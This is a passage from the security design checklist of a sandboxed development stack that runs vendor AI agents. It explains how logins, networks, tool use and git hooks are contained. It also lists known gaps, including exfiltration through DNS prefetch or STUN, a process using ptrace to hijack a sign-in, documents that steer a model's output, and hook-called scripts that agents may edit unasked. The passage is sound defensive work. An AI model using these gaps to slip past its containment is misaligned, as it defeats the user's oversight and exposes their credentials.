  | Folder (on this computer) | Written by | Read by | Mounted | Shape |
  |---|---|---|---|---|
  | `~/.claude/{CLAUDE.md, settings.json, keybindings.json, skills, agents, commands, output-styles, plugins/installed_plugins.json, plugins/known_marketplaces.json, plugins/cache}`, `~/.claude.json`, the same of `~/.claude-bedrock`, `~/.gitconfig` | your tools on this computer | the reader | each alone, read-only, into the reader's throwaway container, for one look or open | yours: never written |
  | `.state/sessions/setup/<nonce>.tsv`, `.state/sessions/consent.tsv` | ./stack and the helper | them only | none | host-only |
  | `.state/requests/ses-<nonce>.json` (`setup-scan`, `setup-fetch`, `setup-copy`) | the web app (after it checked the password) | the helper (as the sessions' requests) | rw into the web app only | a container writes, the host reads |
  | code-state volume `imports/setup-index.json`, `imports/setup-copied.json`; tmpfs `/run/bn-import-stage/setup/` | the code container (from ./stack's stdin) | the code container | the code container only | the container's own |
  | the sandbox's `/home/claude/.claude/…` above, `/home/claude/.claude.json` (MCP), `/home/claude/.gitconfig`, `~/.claude/.devos-ade-trash/` (what a copy replaced: files, folders, `mcp__<name>.json`) | bn-coded (`setup.write`, `setup.git`, `setup.trash`), Claude Code's CLI in the sandbox | the sandbox | the terminal container only | the sandbox's own |

  Tests: every flag case and what is never offered, on a fake home only (`code/test/setup-fixtures.mjs`: fake secrets
  made at run time); hostile homes (links, a FIFO, huge, binary and deep files); the reader's mounts and the helper's
  request shapes (`tests/test_sessions_config.sh`); bn-coded's destinations, links and digests
  (`code/test/bn-coded-setup.test.mjs`); merges, conflicts, keeps and digests end to end against a real bn-coded
  (`code/test/import-setup.test.mjs`); the web app's route (`portal/tests/test_code.py`); the sheet in a browser,
  hostile too (`code/web/e2e/ui_check.py`); and a throwaway stack (`tests/e2e/run.sh --host-config`).
- [ ] **Not covered.** What you copy runs in the sandbox as you chose it: a hook, a status line or a skill's script
  of yours can do anything the sandbox can, and an MCP server's command is fetched from the internet (`npx`) — the
  sheet names them, it cannot judge them. A secret in a shape the scan does not know, or under a name it does not
  know with a value that does not look random — short, or of words —, can still go along in a file or an MCP
  server's URL — you see the text first; and the shapes that count as a secret also catch values that are not (an
  image's digest, a commit's hash, a resource's UUID): such a server is left out until you keep it. Front matter
  grants are read where the front matter is plain; anything else is said, not read. A kept secret is in the sandbox,
  where Claude and anything it runs can read it. A plugin's install is Claude Code's own (its marketplace's code, the
  version it has now); the plugin's files on your computer are never copied. Linux dialogs (`zenity`, `kdialog`) were
  tested with a stub only.

## Your AI subscriptions

Your own AI plans in the sandbox (README: [Your AI subscriptions](../README.md#your-ai-subscriptions)): Claude Code on
your Claude plan (`claude-sub`), Codex, Gemini CLI, Copilot CLI, Cursor CLI and Grok Build. The rule for every one of
them: **only the provider's own, unmodified app uses your plan, signed in with that app's own sign-in, and DevOS ADE
never reads, copies, keeps, passes on or relays a login.**

- [x] **Each provider's own app, as it ships.** Built into the sandbox's image on your computer (never pulled from a
  registry, never published): Claude Code from npm by version and SHA-512 (its lockfile), Codex's and Copilot's
  release files by the SHA-256 their GitHub releases list, Gemini CLI and Grok Build from npm by their lockfiles
  (`npm ci --ignore-scripts`: none of their install scripts runs; Grok's binary is unpacked at build the way its own
  postinstall would, into the read-only image rather than your home folder), Cursor's package by the SHA-256
  DevOS ADE recorded on 2026-10-23 — **Cursor publishes no checksum**, so that one is trust on first use: a file that
  changed since is not kept. A tool whose download or check fails is left out of the image, said in the build and by
  its command (`/usr/local/lib/bn-tools/SKIPPED`); the others stay. Everything of theirs is root's (whatever owner a
  tarball recorded), nothing setuid or setgid, and every link in it relative and leading to something inside the tools'
  folder (none to the home, `/tmp` or a folder outside it) — the build checks all of it and stops when it cannot — and
  read-only at run time; what an app would unpack and run from the home
  folder is unpacked into the image instead (Grok's binary, as its own postinstall would; Copilot's own package, which
  it otherwise extracts into `~/.cache` at its first run and runs from there: `COPILOT_PKG_CACHE_HOME` points at the
  image's copy), and Cursor's script gets no Node compile cache in the home (`NODE_DISABLE_COMPILE_CACHE`). Nothing in
  any of them is changed, and no sign-in method is removed: the launchers on `PATH` (`terminal/bin/`) only pick each
  app's config folder, keep its self-update off (an update would install an unpinned copy into the home folder, first
  on `PATH`; Codex still checks for a newer version and may say one is out — it cannot replace itself here), make what
  they write private (`umask 077`) and start it without the stack's own variables (the gateway and the terminal's
  LiteLLM key, Bedrock's model ids and switches, the shared MCP server's token, AWS's), so the unmodified Claude Code
  uses its own login in `~/.claude-subscription`. A key you export yourself in a shell for another tool (`GH_TOKEN`,
  `GEMINI_API_KEY` …) stays: it is one of that tool's own sign-in methods. `TERMINAL_AI_TOOLS` (`all`, `none` or a
  list) decides which are in the image.
- [x] **No stack MCP server for your plan.** `claude-sub` does not get the stack's shared MCP server (its token is in
  `~/.config/devos-ade/mcp.json`): through it, Chat's knowledge bases and the shared bucket — which it can write —
  would flow to Claude on your plan, under your plan's terms rather than Bedrock's. `CLAUDE_SUB_STACK_MCP=1` in a shell
  gives it for that session, with a warning each time.
- [x] **Its own sign-in, in the sandbox.** Each signs in there with a flow that needs no callback into the sandbox:
  Codex's and Grok's device codes, Copilot's GitHub device flow, Cursor's link that the app polls, Claude Code's and
  Gemini CLI's link with the code pasted back. Your browser talks to the provider; the sandbox talks to the provider;
  DevOS ADE's other containers see none of it. Their logins stay in each app's own file in its own folder of the
  sandbox's home (`terminal-home`): `~/.claude-subscription/.credentials.json`, `~/.codex/auth.json`, `~/.gemini/oauth_creds.json`,
  `~/.copilot/` (plaintext once you agree, as the app asks: there is no keychain in the container),
  `~/.config/cursor/auth.json`, `~/.grok/auth.json`. They survive restarts, updates, rollbacks and `./stack terminal
  disable`; `./stack uninstall` (or `docker volume rm <project>_terminal-home`) removes them. **Backups never hold
  them** (a backup is the databases, the buckets, the local git server's volume when it is on, and `.env`): after a restore elsewhere you sign in again — a login
  copied between computers is what Codex's own docs warn about.
- [x] **Status without the login.** `./stack subscriptions` and Settings' *Check again* run, in the sandbox, each app's
  own status command (`claude auth status`, `codex login status`, `cursor-agent status --format json`) and keep only
  words — signed in yes / no / not known, and which kind from a fixed list (*ChatGPT*, *Claude Max*, *an API key* …):
  `codex login status` prints part of an API key, and only "api-key" is kept of it. Gemini CLI and Grok have no status
  command: whether their login file exists is looked at, never its content (and Gemini's own settings file for the
  sign-in method it names). Copilot keeps its login in the file with its other state: not opened — "not known here".
  The sandbox's answer is untrusted: `./stack` keeps a line only when every field is one of its words
  (`lib/subscriptions.sh subs_parse`), the web app checks them again (`portal/portal/answers.py`), and a hostile sandbox
  can at most claim "signed in".
- [x] **Sign-in and sign-out where you are.** Signing in happens in the terminal like any terminal use (remotely only
  with `REMOTE_TERMINAL`); `./stack subscriptions login TOOL` on this computer runs the same sign-in in the sandbox and
  shows its words as plain text only, each line marked `sandbox│`, cut at 300 characters and 400 lines — no terminal
  escape of the sandbox's reaches this computer's terminal, and nothing it prints passes for a line of `./stack`'s. Your
  keyboard reaches the sandbox only for the two sign-ins that ask something back (Claude Code: the code your browser
  shows; Copilot: whether to keep its login in a file), said first; the others get nothing of this terminal's. Every
  call runs the sandbox's `/usr/local/bin/subscriptions` by its path with the system's `PATH` (never a program of that
  name the sandbox's home put first), and a status answer is read up to 16 KiB inside its deadline. A failed *Check
  again* or *Sign out* says so in this side's words only (the sandbox's text stays in the log). *Sign out* in Settings runs the app's own sign-out in the sandbox, through the update helper
  with the password (a request of fixed fields: the action and a tool id among `claude`, `codex`, `cursor`, `grok` —
  Gemini CLI and Copilot sign out inside their own screens); it does not revoke the login at the provider.
- [x] **Nothing starts from an address alone.** The Terminal tab's *Open*, the Code page's terminal panel and the Chat
  tab's embedded tool load the terminal with `?arg=MODE&arg=TOOL&arg=TOKEN[&arg=FOLDER]`; ttyd (`--url-arg`) hands
  those words to `bn-session` as arguments, never through a shell. TOKEN is a **launch token** the web app makes only on
  your click — in its own page (`POST /api/terminal/launch`: the session, `X-Requested-With`, the web app's Origin), in
  the Code page's terminal menu (`POST /.bn/terminal-launch`: its unlock, its Origin, `X-Requested-With`; the hand-off
  address then carries the token — the same address without one, a link in an answer or a preview, only shows the
  question below), or on the terminal host's own *Open … here?* page
  (`POST /.bn/launch`: that host's Origin, or without one its Referer; a `Sec-Fetch-Site` other than same-origin is refused when sent) — an HMAC over the login, exactly those words
  and when it was made, keyed by the web app's secret and the password (a new password voids them all), refused if made
  before the last *Sign out everywhere*, fresh for 10 minutes, then valid only for reconnecting the terminal it opened
  (12 hours, while the web app runs). The web app's check of every request to the terminal host refuses an address that
  carries words (as ttyd reads them: fragments split at `&` and `;`, URL-decoded, `arg%3D…` included) without a valid
  token for exactly those words, written exactly one way, with a folder that is `/workspace`, a folder of it like the
  Code page's projects or a project folder of this computer (at most 251 bytes — what ttyd still hands on whole —, no control, invisible or
  direction-changing character): a page shows the *Open … here?* question instead — nothing starts until you choose
  *Open* there — and the WebSocket that would start the tool gets 403. A link from another site, a page of the same site
  (a preview, Chat's output) or an old address therefore starts nothing. `bn-session` then takes only `open`/`chat`, a
  tool of its fixed list, a token's form (each acts once, and only within 10 minutes of when it was made — also after
  the sandbox restarted) and a folder that resolves inside `/workspace` or a project folder; anything else is the plain
  attach of before. A tool chosen in the Chat tab earlier is offered again after a reload (*Reopen …*), never started
  by itself. The Code page's `@terminal` does not read a pane of one of these tools, whose screen may show a sign-in's
  one-time code: one marked as such (the tmux pane option `@bn-sub`, which each tool's launcher sets when it starts in
  tmux and `bn-session` sets on the windows it opens for them), one `bn-session` started for one, or one whose
  processes — looked at anew in `/proc` — include one whose command line names the tools' folder or a launcher, whose
  program is one of theirs, or with Claude on your plan's folder in its environment; a pane whose processes cannot be
  looked at whole is not read either. Never by a program's name (a tool runs as `node`, `claude`, a renamed binary).
  **A guard against reading such a screen by accident, not a boundary**: anything in the sandbox can unset the mark or
  hide a process, and can read those screens itself.
- [x] **No login behind an API: the vendors' own interfaces for other apps.** Your plans answer in Chat and on the Code
  page only through the interface each vendor ships for other apps — the Claude Agent SDK (the same, unmodified Claude
  Code), Codex's app server (`codex app-server`), the ACP mode of Copilot CLI, Cursor CLI, Grok Build and Gemini CLI — run in the
  sandbox by bn-coded's `agent` op (fixed argument lists through the launchers, none that approves anything by itself:
  no `--yolo`, `--always-approve`, `--allow-all-tools`, `--force`; the stack's variables out), the app itself making
  every request with its own login there. Nothing on this side reads, refreshes or passes on a login: Codex's request
  to refresh its tokens is refused, ACP's `authenticate` is called only to name a login the tool already has (Cursor's,
  Grok's default), never one that would start a sign-in. Gemini CLI is the exception that proves it: `authenticate` is
  **never** sent to it (it names no default, and its `session/new` signs in by itself with the sign-in the Terminal's
  Gemini CLI holds in `~/.gemini`: an organisation's Code Assist login or an API key it keeps itself; for Chat, its own
  Login with Google in Chat's `~/.gemini`); a session it
  refuses ("Authentication required.", "Gemini API key is missing or not configured.") is "not signed in", with where to
  sign in. LiteLLM never sees these requests (no key of it is used, no
  dollar is counted).
- [x] **Chat: a separate connection, Open WebUI's alone.** Open WebUI reaches the code container's
  OpenAI-compatible endpoint (`:8096`) through the main Caddy's internal site (`caddy:8098`, unpublished, those two
  paths only) — never over a network the two share: Open WebUI signs a request's `X-Portal-User` in by email alone,
  so a container beside it could sign in as you — with a key only they have (`CODE_CHAT_KEY`, made by `./stack code
  enable`, never in the sandbox or on a command line); the endpoint lists only the subscriptions signed in now (the sandbox's own `subscriptions status`,
  words only), caps requests (24 MiB) and answers (2 MiB), and treats what comes back as plain text.
- [x] **Chat's own sandbox: none of your files, sign-ins of its own.** Chat's conversations never run where your
  workspace is. They run in `subs-chat`, a container of the sandbox's image with a home of its own (a tmpfs, new at each
  start: none of the sandbox's dotfiles, shell files or `~/.config`) and sign-ins of its own: each Chat tool's folder
  (`~/.claude-subscription`, `~/.codex`, `~/.copilot`, `~/.gemini`, `~/.grok`) a volume of Chat's alone (`subs-chat-claude`,
  `subs-chat-codex`, `subs-chat-copilot`, `subs-chat-gemini`, `subs-chat-grok`), signed in there with the tool's own flow (`./stack
  subscriptions login TOOL --chat`; Settings › Models & providers has a Chat line on each card). The terminal's sign-ins
  are never mounted there, nor Chat's in the terminal, and nothing copies a login between them: the terminal cannot
  read a Chat conversation or plant a file Chat's tools run (a Codex `notify`, a hooks file), and a Chat turn cannot
  plant one the terminal's tools would run with your workspace and keys. Chat's folders are writable, because each tool
  writes there: its login when it renews it, and the sessions a conversation takes up again (Codex's rollouts, Copilot's
  session state, Grok's sessions, Claude's transcripts). Nothing else of yours: no workspace, no project folder (neither is mounted), no LiteLLM key, no MCP token, not on
  the terminal's network (its gateway, LiteLLM, shared-mcp: no name resolves there; its one network is the egress proxy's, which the terminal is on too — a dev server of yours listening on every address in the terminal answers it there, and Chat's agents have no tool to ask), `read_only`, `cap_drop: ALL`,
  `no-new-privileges`, 2 GB, 512 processes; its way out is always through an egress proxy: the terminal's by default;
  while the terminal's way out is the direct one (`TERMINAL_EGRESS=host`, which puts the terminal beside this
  computer's services) one of its own instead — `chat-egress` (`compose.code-egress.yaml`): the terminal proxy's image
  and rules (public addresses only, on ports 80, 443 and 22, checked after its own lookup; `TERMINAL_EGRESS_ALLOW` /
  `_DENY` narrow it alike), hardened alike (a test keeps the two definitions equal), Chat's sandbox alone with it on
  `chat-proxy` (internal) and only the proxy also on `chat-out` — so Chat's sandbox never shares a network with the
  terminal there, and the proxy refuses this computer's services and your network (once the terminal's way out is no
  longer `host`, or the Code page is off — `./stack code disable` and `./stack terminal disable` remove it
  themselves —, `chat-egress` is removed before anything of the stack starts again —
  `./stack up` (the terminal off or its folder missing too), the terminal's and the Code page's setup, update and
  enable, `./stack project apply` / `add` (the sandbox restarted for its folders), `./stack restore` — even when that
  start then fails); on Linux, as from every internal
  network here (the terminal's `terminal-proxy` too), this computer itself stays reachable at the network's gateway
  address — services listening on `0.0.0.0` — (Docker Desktop on macOS has no such path); with no way out (`off`) no
  network at all, and Chat's models are greyed, saying why. Without that
  overlay (a run of compose that lacks it) it is on a network of its own with nothing else on it and no way out
  (`subs-chat-internal`), never the stack's default one; and bn-coded in Chat's role does not start where one of the
  stack's own names resolves — or where a lookup of one does not answer in time, twice: not known to be out of reach
  counts as reachable. Its one program
  is bn-coded in Chat's role, which runs Chat's conversations and nothing else (no file, Git, project or session op; Make it a project hands a chat to the Code page through the browser, [above](#make-it-a-project-from-chat), and gives Chat no such op);
  the workspace's bn-coded refuses a Chat conversation. The code container reaches it on one socket of its own
  (`chat-socket`).
- [x] **No tools in Chat.** Each conversation runs in an empty folder of its own (`~/.bn-chat/<32 hex>`, made by
  bn-coded, never through a link), each tool with every switch it has that turns its tools off: Claude Code with
  `--tools=` (no built-in tool), `--strict-mcp-config` and no MCP server, `--setting-sources=` (no settings files) —
  each exactly once, and nothing that adds a tool, a server, a folder or settings (bn-coded refuses a Chat
  conversation otherwise) — and `CLAUDE_CODE_DISABLE_ATTACHMENTS=1` (Claude Code otherwise reads an `@path` of a prompt
  into it before the model runs, tools or not), under managed settings of Chat's own (`terminal/managed/chat.json`:
  every file read and write denied, shell and web fetch denied, no hooks, no Bypass or Auto mode); an `@` in Chat's text
  not right after a letter or a digit reaches every agent as `＠`, whatever follows (`@~/.ssh/…`, `@"my notes.md"`,
  `@@/path`, `@$HOME`; after CJK punctuation such as `。、？！` too — an e-mail address keeps its `@`), and so in a quoted
  conversation; what an answer
  can make your browser fetch is limited by Chat's page (below); Codex without its shell, MCP servers, web search, apps, plugins, skills, browser
  and images, no AGENTS.md, asking before anything it does not count as safe; Copilot with an empty list of available
  tools, no MCP server of its own, no instructions files, no temp folder, its shell, writes and URLs denied; Grok with
  an empty list of tools, no web search, no subagents; Gemini CLI with no tool at all (below). Cursor is not a Chat model: it has no switch that turns its
  tools off (its Ask mode is a mode, which an agent can leave). Those switches are the vendors' — Copilot's and Grok's
  are their documented flags, which this page cannot see work without a sign-in (the e2e checks stop at the sign-in) —
  and they are what keeps a tool from running: what holds whatever they let through is this side, after the fact.
  Every permission question is refused, and at the first sign of a tool call — ACP's `tool_call` or a permission
  question, a Codex item that is not an answer (when it starts, or only once it is done) — the agent's process is
  killed there and then, with what it started (its own process group in the sandbox), not asked to stop; nothing it
  says after that sign reaches the answer. What left its group (a process started with `setsid`, `forkpty` or
  `setpgid`) is killed too: no tool ever runs in Chat's sandbox, so whatever is there in no session of bn-coded's own,
  of a check it runs, of an agent running now (never the one being ended) or of what `docker exec` put in (`./stack
  subscriptions login TOOL --chat` and the sign-in it runs, a health check) is killed — when an agent is killed, when
  one ends, and every 5 seconds: everything in the sandbox is stopped at once first (`kill(-1, SIGSTOP)`: every process
  bn-coded may signal but itself and the container's init — so nothing can start another meanwhile, and none slips past
  by forking first), stopped again while one that was being made as the signal went round still runs (at most 5
  rounds), sorted on that still picture, each one that is not spared killed by its exact pid, its start time read
  again just before (never a pid that names another process since), and then everything else let go on (`SIGCONT`):
  bn-coded's own children and the live agents are only paused for that moment. An agent's end is its end: 2
  seconds after it exits the code container hears so, even while something it started holds its output open; and a
  turn waits at most 10 seconds after a tool's first sign before it stops waiting and closes that agent's
  connection. A tool that runs by itself before any sign of it reaches here (one its switches let through and it
  approves itself) is not stopped by this. Nor is what it does to a spared session: a process that is there while you
  sign in for Chat (at most until the next sweep, 5 seconds) could attach to `./stack subscriptions login TOOL --chat`
  or the sign-in it runs (`ptrace`, `/proc/<pid>/mem`: the same user, as the kernel allows it) and act inside it —
  read that sign-in, or start what it likes as part of that session, which the sweep spares until the login ends. The answer says that a tool was reached for — never the tool's title, the
  agent's own words (the code container's log has it) — and that agent session is dropped: the chat goes on in a new
  one, with the conversation quoted. Of what a tool could still read without asking, there is the empty folder and the home's
  sign-ins — never a file of your workspace. What a conversation was is kept as a hash of your prompts
  (`conversations.json` in the code container's volume: which session goes on); the sessions themselves are the
  tools' own, in Chat's sandbox.
- [x] **Chat: what an answer can make the browser fetch.** Open WebUI sends no policy of its own; Caddy sends Chat's
  site one (`caddy/Caddyfile` `chat_csp`, the same on the remote sites): images, audio and video only from Open WebUI
  itself, `data:` and `blob:`; frames only its own; no plugins; forms posted only to it; no `<base>`; requests
  (fetch, beacons, WebSockets), fonts, scripts, style sheets and anything else (a prefetch, a manifest:
  `default-src`) only from it — everything its own page loads and connects to is there — and no Referer. Its
  scripts may be inline (its page's own), use eval (Vega charts, HEIC images, docx files, a tool's code) and
  WebAssembly (the Python runner, Pyodide) and start `blob:` workers: none of that reaches another host. So an
  answer's markdown image, a `<video>` or an `<iframe>` it carries, or a form, cannot take what a model read to another
  server — the classic way out of a chat, which a document the model read can steer. By default an answer's html code
  block opens in Open WebUI's Artifacts panel only when you click its preview (`detectArtifacts` off: each user can
  turn it back on, and then one opens as the answer arrives); there, in a sandboxed frame of its own (an opaque origin: no cookies of Open WebUI's, no popups, no
  navigating the page around it), it has Chat's policy too (a srcdoc document inherits its parent's) and the one Open
  WebUI writes into its `<head>` (`IFRAME_CSP`: the Code page's artifact viewer's, `connect-src 'none'`) — and one that
  hides its `<head>` from Open WebUI (in a comment: the policy lands there) still has Chat's. Its frame cannot be sent to
  another site either (`location = …`, a refresh: the embedding page's `frame-src` decides where its frames go). The
  e2e checks each of these is refused and never requested (`browser/chat-images-own-only`), and that Open WebUI's own
  page works under the policy — its images, code highlighting, Mermaid, the Artifacts panel — with no CSP error of its
  own (`browser/chat-own-page-under-policy`).
- [x] **Chat's one public route: the Python runner's static files — a deliberate exception.** Open WebUI runs Python
  blocks with Pyodide in a sandboxed frame of its own (an opaque origin), which sends no cookie and says
  `Origin: null`, so the session check and the same-site guard would refuse what it loads. Caddy answers exactly
  these requests without either (`caddy/Caddyfile` `chat_runtime`, first on every Chat site, local and remote): GET or
  HEAD whose request target, exactly as it arrived — not decoded, not cleaned (Caddy's path matchers clean `../` and
  `//`; the upstream would not) — is `/pyodide/` and one file name of plain characters, with no query: any `%`, a dot
  first, `..`, `//`, `\`, `;` or `?` and it is the gated route. It is sent on as exactly that path (Open WebUI gets the
  bytes that were checked). Nothing that says who you are is passed on — no cookie (the session's included), no
  `X-Portal-User` (Open WebUI's trusted sign-in header), no proxy secret, no `Authorization` — so Open WebUI answers
  them as it answers anyone; nothing it
  sets comes back; the answer allows any origin to read it, never with credentials; and Chat's policy holds there as
  everywhere. What is there is public and static, the same for everyone: Pyodide's runtime from the Open WebUI image,
  the wheels our build vendored into it, and Pyodide's lock of them (`pyodide-lock.json`) — never Pyodide's console
  pages (`console.html`, `console-v2.html`: the build removes them) nor the build's own report of what it vendored
  (`/opt/bn-vendor`, outside what Open WebUI serves: `./stack status` reads it); an unknown name
  gets Open WebUI's own not-found answer, which holds nothing of anyone. Everything else under `/pyodide/` — another method, a
  folder, a dot first — is behind the session check, and an opaque origin is still refused everywhere else.
  The packages: Pyodide's lock names its CDN for every one, which Chat's page never reaches (its policy: requests to
  itself only — unchanged). So the stack builds its own Open WebUI image (`open-webui/`: the pinned image, by digest,
  as its base; `<project>/open-webui:local`, never pulled), whose build reads the image's own lock, downloads the
  wheels of `open-webui/packages.txt` (micropip, numpy, pandas, matplotlib) and what they need from the lock's own
  URLs, checks each against the lock's sha256, puts them beside Pyodide and names them in the lock by their bare names
  — and only those, and only with everything they need: a wheel that fails or does not match is left out and said
  (the build goes on; `./stack status`), and nothing downloaded is run at build time (`python3 -I`; https only, a
  redirect only to https on the lock's own host; a timeout for each network operation, never past the time left, and
  a deadline for each download, kept by a watchdog — a server that drips a byte at a time cannot outlast it; a cap each
  and in all; a file name two packages of the lock share is left out; it writes Pyodide's folder
  and its report's alone). Any other package keeps its CDN URL, and its import fails
  with Chat's policy refusing the request (the e2e: `browser/chat-python-runner`, `-numpy`, `-not-vendored`,
  `http/chat-python-runtime-public-and-exact`; the remote harness checks that no cookie reaches Open WebUI there).
- [x] **LiteLLM's Python is compiled when its image is built, never while it runs.** LiteLLM holds every provider key.
  The upstream image ships its packages as source only, so each new container compiled them again (about 6 s of a
  start). The stack builds its own LiteLLM image (`litellm-image/`: the pinned image, by digest, as its base;
  `<project>/litellm:local`, never pulled) whose one added step runs `python -m compileall` over the image's own
  site-packages, beside their sources. Nothing LiteLLM runs can write the bytecode it later runs: no cache volume, no
  `PYTHONPYCACHEPREFIX`, no other setting; the image's entrypoint, command, user and folders are the pin's. A compiled
  file is used only while its source is unchanged (the default check of the source's time and size), and the sources in
  the image never change. The config folder, mounted read-only, is not compiled. (`tests/test_litellm_image.sh`.)
- [ ] **What Chat's page and an artifact can still do.** A name the browser looks up on its own for a host a document
  names — DNS prefetching, a `<link rel=preconnect>` — and a WebRTC peer connection's STUN request to a server the
  document names are governed by no directive of Chat's policy: the host name, or the request, can carry a little out.
  A tool you installed in Open WebUI can show its own HTML (an embed) in a frame that may open a popup, and a popup is
  a page of its own, outside this policy. By default artifacts are off until you click one, and run only then
  (`detectArtifacts`: a user who turns it back on has them open, and run, as an answer arrives).
- [ ] **What Chat's page no longer loads from elsewhere.** Open WebUI's own page would fetch a few things from other
  hosts, which the policy refuses: Kokoro, its speech in the browser (its WebAssembly from cdn.jsdelivr.net — the stack
  reads aloud with your system's voices), Python packages our Open WebUI image does not vendor (cdn.jsdelivr.net), a PDF
  shown in a new window (pdfobject from cdnjs), and the favicons of cited web pages.
- [ ] **What Open WebUI puts in a system message is the chat app's.** A Chat model on your plan takes a leading system
  message as the chat app's instructions (and says so to the agent); Open WebUI puts what it retrieved there too — a
  knowledge base's passages, your saved memories — so they reach the agent as instructions of the chat app, not as
  your words.
- [x] **The Code page's agents ask you.** A Codex, Copilot, Cursor or Grok session asks through the same permission
  cards (*Allow once*, *Always* for this session — the tool's own "allow always" —, *Deny*; unanswered: denied after
  the usual minutes); Read only and Plan refuse its changes and commands without asking; Accept edits lets a file
  change through without asking only when the sandbox (bn-coded's `paths.plain`) says every path it names is plain —
  and first, that nothing git on your computer would run there could be steered by the edit. That is decided from the
  repository's own config, not by listing what git runs (that list does not end: include targets, fsmonitor commands,
  an absolute hooks path …): the repository is the first folder with a `.git` from the project's up to the workspace (a
  `.git` folder with its `HEAD`, or a `gitdir:` file followed only to a real folder of the workspace, its `commondir`
  the same way; a folder of this computer: itself alone); every config git reads for that checkout — the common one,
  the gitdir's, `config.worktree`, each submodule's — is read with a grammar stricter than git's (blank lines, whole-line
  comments, a `[section]` or `[section "sub"]` header alone on its line, `key = value` or a bare key; no `\`, `#`, `;`,
  continuation or inner quotes; printable ASCII — and in a value also UTF-8 text, a name like José or a description in
  any script, but never a control character, a line or paragraph separator, a direction mark or override, a BOM or a
  character that stood for bytes that were no UTF-8), and every key must be one that never names a program or a path git or
  a tool of your computer loads: core's format and file-system flags, a remote's URL (an `https://`, `http://`,
  `ssh://`, `git://`, `file://`, `git+ssh://` or `ssh+git://` URL — those prefixes exactly, in lower case, as git
  compares them —, a scp-like `host:path` or a local path; never a transport helper, `<name>::…` (a name that starts
  with a digit, or none at all: `9x::…`, `::…`, as git reads them), nor another scheme (`9x://` too) or another case of
  one: git runs `git-remote-<name>` for those), fetch and push refspecs, a branch's
  tracking (its remote and push remote checked the same way when they hold a URL; VS Code's and the GitHub PR
  extension's keys included), your name, email and signing key, pull, push, fetch, gc's numbers, booleans and dates
  (never `gc.recentObjectsHook`, a command, nor `gc.repackFilterTo`, a path), colours (each command's slots by their
  exact names), rerere, the conflict style, commit signing, a submodule's URL (as a remote's), branch and
  `update` (checkout, rebase, merge or none), the object format, git-lfs's settings one by one (never `lfs.storage`, a
  folder it loads from, nor its custom transfers, extensions or standalone transfer agent, programs it runs) and its
  filter exactly as `git lfs install` writes it, and `core.hooksPath` only as a plain relative folder of the repository
  in printable ASCII (its top folder is then guarded; a zero-width or other character could name another folder on a
  disk that folds names) — each key by its exact name: one git adds later is not on the list. Anything else — an include, an fsmonitor, a filter, a
  diff driver, an alias, an editor, a pager, `sshCommand`, a credential helper, `gpg.program`, `core.worktree` …, a
  config that cannot be read whole or plainly, a link on the way — and no path is plain: every edit asks, and the
  session says why once, in the page's own words (what the repository named — a key, a name — is shown apart, as the
  sandbox's: a key cannot speak in the page's voice). Nothing is plain either while a folder git runs hooks from —
  each git folder's `hooks/` (the worktree's, the common one's, every submodule's under `modules/`, 8 levels deep), each
  `core.hooksPath`, and `.githooks`, `.husky` and `.husky/_` whatever the config here says (a `core.hooksPath` in your
  computer's own git config is not visible to the sandbox) — is a link or holds one anywhere in it
  (`.git/hooks/pre-commit -> ../../scripts/pre-commit.sh`, `.git/hooks -> ../githooks`, `.husky/pre-commit ->
  ../scripts/x.sh`: git runs what they point to, a file of the project an agent could otherwise change), named as a disk
  that folds names opens it (`.git/Hooks`, `.HUSKY` — case and Unicode folding; HFS+, which also ignores characters
  such as zero-width ones when it compares names, is not supported: those are not folded here), or cannot be listed
  whole (past 512 entries or 4 folders deep). Not looked into: the hooks of another repository inside the project (a
  nested one, or one whose git folder was made apart with `--separate-git-dir`) — a link there to a file of the
  project leaves that file plain; git runs those hooks when you commit, check out, merge, rebase or push in that
  repository. Nor a `core.hooksPath` in your computer's own git config that names another folder: the sandbox does not
  see that config (`.githooks`, `.husky` and `.husky/_` are looked at whatever any config says). **Edits to scripts a
  hook calls by name go ahead without asking** (`npm test`, a `make` target, `scripts/check.sh` …) — those scripts stay
  plain files, as with Claude Code's own Accept edits: the watchlist shows a change to them only where it watches them
  (`package.json` when a hook runs package scripts). The Workspace itself has no trust step, so there every edit asks; a folder of this computer
  with no repository in it here asks too (a repository around it on your computer is not visible in the sandbox;
  noting one when you add the folder would not change that, so it is not noted). Then nothing is plain either while an
  entry named like a guarded one (below) is a link in the project's folder, the git root, a folder between them or a
  folder on a path's way. A path is never plain inside another repository on its way — a folder below the project's
  with a `.git` (a vendored or nested repository, a submodule: git runs that one's hooks and config when you commit
  there), or one shaped like a bare repository (`HEAD`, `objects/` and `refs/`) — nor when it would put one together: a
  `HEAD` or `config` beside `objects/` or `refs/`, `objects/` or `refs/` beside a `HEAD` (the request's own paths
  count as there, and what earlier requests wrote is there). A path is then plain when it is absolute, inside the folder, at most 64 parts, no part of it
  `.git`, `.github`, `.vscode`, `.idea`, `.zed`, `.claude`, `.mcp.json`, `.husky`, `.githooks`, `.devcontainer`,
  `.envrc`, `.pre-commit-config.yaml`, lefthook's files and folders (`lefthook` or `.lefthook`, `-local` or not, any of
  `.yml` `.yaml` `.toml` `.json` `.jsonc`), lint-staged's (`.lintstagedrc*`, `lint-staged.config.*`), `.yarnrc.yml`,
  `.pnpmfile.cjs`, a `*.code-workspace`, a `lsp.json`, another agent's folder or file (`.roo`, `.kiro`, `.continue`,
  `.amazonq`, `opencode.json`) or a tool's own folder (`.codex`, `.cursor`, `.grok`, `.gemini`, `.copilot`, `.agents`,
  `.claude-plugin`), not at or below a git folder or `core.hooksPath`'s top folder, each name compared as a disk that
  folds names opens it (compatibility-normalized and case-folded in full, to a fixpoint: `.curſor` is `.cursor`, `claẞ`
  is `class`), each part that is there spelled exactly as its folder lists it (never another entry the disk would open
  by that spelling), no link on its way or at its end, no other name for the file (a hard link); each folder is read
  once per request, and a request answers within 2 seconds (past them: the rest is not plain). It asks for everything
  else: a move (its destination is not always said), a change naming no path, Codex's request for a folder of its own
  to write in
  (`grantRoot`), a path that is not plain. An ACP agent runs only in the modes of
  an allowlist per tool, by the ids the pinned version reports — Cursor's `agent`, `plan`, `ask`; Copilot's
  protocol `#agent` and `#plan` (its `#autopilot` turns allow-all on); Grok's `default`, `ask`, `plan` (its
  `acceptEdits` writes without asking; Grok's ACP ids are not confirmed without a sign-in, so another id ends the
  session); Gemini CLI 0.65.0's `default` and `plan` (its `autoEdit` writes without asking, which this side's Accept edits
  does per path, and `yolo` never) — whether it gives its mode as a mode or as a config option of the mode category, and only while every
  other config option but its model's, its model's parameters' and its thinking level's (an allowlist: an "Auto-run"
